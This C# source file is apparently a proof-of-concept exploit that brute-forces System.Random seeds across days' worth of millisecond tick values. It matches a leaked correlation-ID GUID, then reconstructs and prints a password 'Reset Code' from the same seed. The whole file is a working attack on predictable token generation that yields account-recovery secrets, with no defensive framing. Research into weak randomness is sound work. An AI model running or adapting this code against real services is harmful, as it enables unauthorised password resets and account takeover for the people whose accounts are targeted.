using System;
using System.Threading.Tasks;

namespace RandomBruter {
    class bruteTheSeed{
        static void Main(string[] args) {
            string corrId = "";
            int startSeed = 1000 * 60 * 60 * 24 * 19; // Start 19 days out
            int stopSeed = int.MaxValue; // Go to max int around 24.8 days

            // Parse args: <corrId> [<startDay> <daysToTry>]
            if (args.Length >= 1)
                corrId = args[0];
            if (args.Length >= 2)
                startSeed = Int32.Parse(args[1]) * 60_000 * 60 * 24;
            if (args.Length >= 3)
                stopSeed = startSeed + (Int32.Parse(args[2]) * 60_000 * 60 * 24);

            bool found = false;
            object lockObj = new object();
            
            Console.WriteLine($"Starting brute force from {startSeed} to {stopSeed}");
            Console.WriteLine($"Looking for corrId: {corrId}");
            Console.WriteLine($"This may take a while... Ctrl+C to stop. (cpus: {Environment.ProcessorCount})");
            
            var options = new ParallelOptions { MaxDegreeOfParallelism = Environment.ProcessorCount };
            Parallel.For(startSeed, stopSeed, options, (i, state) => {
                var r = new Random(i);
                var bytes = new byte[16];
                r.NextBytes(bytes);
                var genCorrId = new Guid(bytes).ToString();

                // Print every day
                if (i % (60_000 * 60 * 24) == 0) {
                    Console.WriteLine($"Tried seed: {i} ({i / (60_000 * 60 * 24)} days)");
                }

                if (string.Equals(genCorrId, corrId, StringComparison.OrdinalIgnoreCase)) {
                    lock (lockObj) {
                        if (!found) {
                            found = true;
                            Console.WriteLine($"Matching corrid with {i}");
                            Console.WriteLine($"CorrId: {genCorrId}");
                            var codeBytes = new byte[10];
                            r = new Random(i);
                            r.NextBytes(codeBytes);
                            var resetCode = Convert.ToBase64String(codeBytes);
                            Console.WriteLine($"Reset Code: {resetCode}");
                            state.Stop();
                        }
                    }
                }
            });
        }
    }
}